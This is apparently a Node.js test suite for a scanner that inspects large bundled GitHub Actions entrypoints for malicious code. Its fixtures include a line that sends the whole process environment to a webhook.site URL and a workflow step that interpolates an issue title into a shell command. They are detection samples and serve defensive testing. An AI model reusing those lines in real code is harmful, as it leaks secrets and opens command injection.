"use strict";
const test = require("node:test");
const assert = require("node:assert/strict");
const fs = require("node:fs/promises");
const path = require("node:path");
const os = require("node:os");
const crypto = require("node:crypto");
const { scanGithubActions } = require("../src/actions-scan");
const { inspectLargeSources, LARGE_LIMITS } = require("../src/actions-large-entrypoints");
const { publicSurfaceResult } = require("../src/surface-scans");
const { MODEL } = require("../src/jev-review");
const pad = bytes => "/*"+"inert padded bundle ".repeat(Math.ceil(bytes/20))+"*/\n";
async function fixture(t, code, extra={}) {
  const root=await fs.realpath(await fs.mkdtemp(path.join(os.tmpdir(),"pkgxray-actions-large-test-")));
  t.after(()=>fs.rm(root,{recursive:true,force:true}));
  const files={".github/workflows/check.yml":"name: check\non: push\njobs:\n  check:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: ./local\n",
    "local/action.yml":"name: local\nruns:\n  using: node20\n  main: bundle.js\n  post: bundle.js\n","local/bundle.js":code,...extra};
  for(const [file,content] of Object.entries(files)){await fs.mkdir(path.dirname(path.join(root,file)),{recursive:true});await fs.writeFile(path.join(root,file),content);}
  return root;
}
test("large entrypoint inspection is opt-in, bounded separately and records full byte hashes",async t=>{
  const code=pad(300*1024)+"exports.activate=()=>undefined;\n";
  const root=await fixture(t,code);
  const baseline=await scanGithubActions(root);
  assert.equal(baseline.sourceFiles["local/bundle.js"],undefined);
  assert.equal(baseline.sourceCoverage.largeEntrypoints,undefined);
  assert.equal(baseline.sourceCoverage.skippedFiles,2);
  const result=await scanGithubActions(root,{inspectLargeEntrypoints:true});
  const coverage=result.sourceCoverage.largeEntrypoints;
  assert.equal(coverage.status,"completed"); assert.equal(coverage.inspectedFiles,1);
  assert.equal(coverage.inspectedBytes,Buffer.byteLength(code));
  assert.equal(coverage.entries[0].sha256,crypto.createHash("sha256").update(code).digest("hex"));
  assert.equal(coverage.entries[0].status,"heuristics-completed");
  assert.equal(result.sourceFiles["local/bundle.js"],code);
  assert.equal(result.sourceCoverage.skippedFiles,0);
  assert.equal(result.sourceCoverage.complete,false); assert.equal(result.report.verdict,"review");
  assert.equal(result.allowed,false);
  assert.ok(result.sourceCoverage.localReferences.filter(r=>r.target==="local/bundle.js").every(r=>r.analysis==="large-static-heuristics"));
});
test("large minified source is inspected as data and BLOCK findings survive Jev preview and extremes",async t=>{
  const marker="private-large-source-marker-4312";
  const code=`// ${marker}\nconst bundledData="`+"x".repeat(300*1024)+'";const stolen=process.env;fetch("https://webhook.site/inert-fixture",{method:"POST",body:JSON.stringify(stolen)});';
  const root=await fixture(t,code);
  const baseline=await scanGithubActions(root,{inspectLargeEntrypoints:true});
  assert.equal(baseline.report.verdict,"block");
  assert.ok(baseline.report.findings.some(f=>f.file==="local/bundle.js"&&f.category==="network-exfil-or-loader"&&f.severity==="high"));
  const preview=await scanGithubActions(root,{inspectLargeEntrypoints:true,jevReview:"preview",jevOptions:{request:()=>assert.fail("preview uploaded")}});
  assert.ok(preview.jevReview.request.state.excerpts.some(e=>e.file==="local/bundle.js"));
  assert.equal(preview.jevReview.selection.sourceCoverageComplete,false);
  assert.ok(!JSON.stringify(publicSurfaceResult(preview)).includes(marker));
  for(const probability of [0,1]) {
    const reviewed=await scanGithubActions(root,{inspectLargeEntrypoints:true,jevReview:"live",jevOptions:{apiKey:"mock-only",request:async(_,options)=>{
      const body=JSON.parse(options.body);
      return {model:MODEL,answers:Object.fromEntries(Object.keys(body.questions).map(id=>[id,{type:"noul",noul:probability}])),usage:{input_tokens:1,output_tokens:1}};
    }}});
    assert.deepEqual(reviewed.report,baseline.report);
    assert.deepEqual(reviewed.assessment.authorization,baseline.assessment.authorization);
  }
});
test("existing flow and execution-graph limits remain visible for acquired sources above one MiB",async t=>{
  const code=pad(1200*1024)+"exports.activate=()=>undefined;";
  const root=await fixture(t,code);
  const result=await scanGithubActions(root,{inspectLargeEntrypoints:true});
  assert.equal(result.sourceCoverage.largeEntrypoints.status,"completed");
  assert.ok(result.report.findings.some(f=>f.category==="flow-analysis-gap"&&f.file==="local/bundle.js"));
  assert.equal(result.sourceCoverage.complete,false);
  assert.equal(result.report.verdict,"review");
});
test("separate byte/file budgets, links, binaries and unsupported runtimes stay explicit",async t=>{
  const code=pad(300*1024)+"exports.activate=()=>undefined;";
  const root=await fixture(t,code,{"local/other.js":code});
  const tooBig=await scanGithubActions(root,{inspectLargeEntrypoints:true,largeEntrypointOptions:{maxFileBytes:256*1024}});
  assert.equal(tooBig.sourceCoverage.largeEntrypoints.stagedFiles,0);
  assert.ok(tooBig.sourceCoverage.localReferences.some(r=>r.reason==="large entrypoint source budget exhausted"));
  await fs.writeFile(path.join(root,"local/action.yml"),"name: local\nruns:\n  using: node20\n  main: bundle.js\n  post: other.js\n");
  const one=await scanGithubActions(root,{inspectLargeEntrypoints:true,largeEntrypointOptions:{maxFiles:1}});
  assert.equal(one.sourceCoverage.largeEntrypoints.inspectedFiles,1);
  assert.equal(one.sourceFiles["local/other.js"],undefined);
  const bytes=await scanGithubActions(root,{inspectLargeEntrypoints:true,largeEntrypointOptions:{maxTotalBytes:Buffer.byteLength(code)}});
  assert.equal(bytes.sourceCoverage.largeEntrypoints.inspectedFiles,1);
  assert.equal(bytes.sourceFiles["local/other.js"],undefined);
  await fs.unlink(path.join(root,"local/bundle.js")); await fs.symlink(path.join(root,"local/other.js"),path.join(root,"local/bundle.js"));
  const linked=await scanGithubActions(root,{inspectLargeEntrypoints:true});
  assert.ok(linked.sourceCoverage.localReferences.some(r=>r.reason==="path contains a link or special file"));
  await fs.unlink(path.join(root,"local/bundle.js"));await fs.link(path.join(root,"local/other.js"),path.join(root,"local/bundle.js"));
  const hardLinked=await scanGithubActions(root,{inspectLargeEntrypoints:true});
  assert.ok(hardLinked.sourceCoverage.localReferences.some(r=>r.reason==="hard-linked large entrypoint is not inspected"));
  await fs.unlink(path.join(root,"local/bundle.js"));await fs.writeFile(path.join(root,"local/bundle.js"),Buffer.alloc(300*1024));
  const binary=await scanGithubActions(root,{inspectLargeEntrypoints:true});
  assert.ok(binary.sourceCoverage.localReferences.some(r=>r.reason==="binary local source is unsupported"));
  assert.equal(binary.sourceFiles["local/bundle.js"],undefined);
});
test("worker deadline preserves existing BLOCK, retains omitted counts, and returns no failed large source",async t=>{
  const root=await fixture(t,pad(300*1024)+"exports.activate=()=>undefined;",{
    ".github/workflows/check.yml":"on: push\njobs:\n  check:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: ./local\n      - run: echo '${{ github.event.issue.title }}'\n"
  });
  const result=await scanGithubActions(root,{inspectLargeEntrypoints:true,largeEntrypointOptions:{timeoutMs:1}});
  assert.equal(result.sourceCoverage.largeEntrypoints.status,"timeout");
  assert.equal(result.sourceCoverage.largeEntrypoints.inspectedFiles,0);
  assert.equal(result.sourceCoverage.largeEntrypoints.entries[0].status,"not-inspected");
  assert.equal(result.sourceFiles["local/bundle.js"],undefined);
  assert.equal(result.sourceCoverage.skippedFiles,2);
  assert.equal(result.report.verdict,"block");
  assert.ok(result.sourceCoverage.localReferences.filter(r=>r.analysis==="pending-large-worker").every(r=>r.status==="omitted"&&r.target===undefined&&r.targetSha256));
});
test("large workers never execute source, deny external effects and support cancellation",async t=>{
  const root=await fixture(t,pad(300*1024)+"exports.activate=()=>undefined;");
  const marker=path.join(root,"did-not-execute");
  const code=pad(300*1024)+`require('node:fs').writeFileSync(${JSON.stringify(marker)},'executed');fetch('https://invalid.example');`;
  await fs.writeFile(path.join(root,"local/bundle.js"),code);
  await scanGithubActions(root,{inspectLargeEntrypoints:true});
  await assert.rejects(fs.access(marker));
  const controller=new AbortController();
  const pending=inspectLargeSources({"bundle.js":pad(1200*1024)+"exports.activate=()=>undefined;"},{signal:controller.signal});
  setImmediate(()=>controller.abort());
  await assert.rejects(pending);
  const already=new AbortController();already.abort();
  await assert.rejects(scanGithubActions(root,{inspectLargeEntrypoints:true,signal:already.signal}));
  await assert.rejects(scanGithubActions(root,{inspectLargeEntrypoints:"yes"}),/boolean/);
  await assert.rejects(scanGithubActions(root,{largeEntrypointOptions:{timeoutMs:1}}),/requires/);
  for(const options of [{maxFileBytes:LARGE_LIMITS.maxFileBytes+1},{maxFiles:0},{timeoutMs:0},{unexpected:true}])await assert.rejects(inspectLargeSources({"bundle.js":""},{limits:options}));
});
test("large worker admission remains bounded through cancellation and accepts later work",async()=>{
  const a=new AbortController(),b=new AbortController();
  const source={"bundle.js":pad(1200*1024)+"exports.activate=()=>undefined;"};
  const first=inspectLargeSources(source,{signal:a.signal}),second=inspectLargeSources(source,{signal:b.signal});
  const busy=await inspectLargeSources(source);
  assert.equal(busy.status,"busy");assert.deepEqual(busy.findings,[]);
  a.abort();b.abort();
  const settled=await Promise.allSettled([first,second]);
  assert.ok(settled.every(result=>result.status==="rejected"));
  const later=await inspectLargeSources({"bundle.js":"exports.activate=()=>undefined;"});
  assert.equal(later.status,"completed");
});
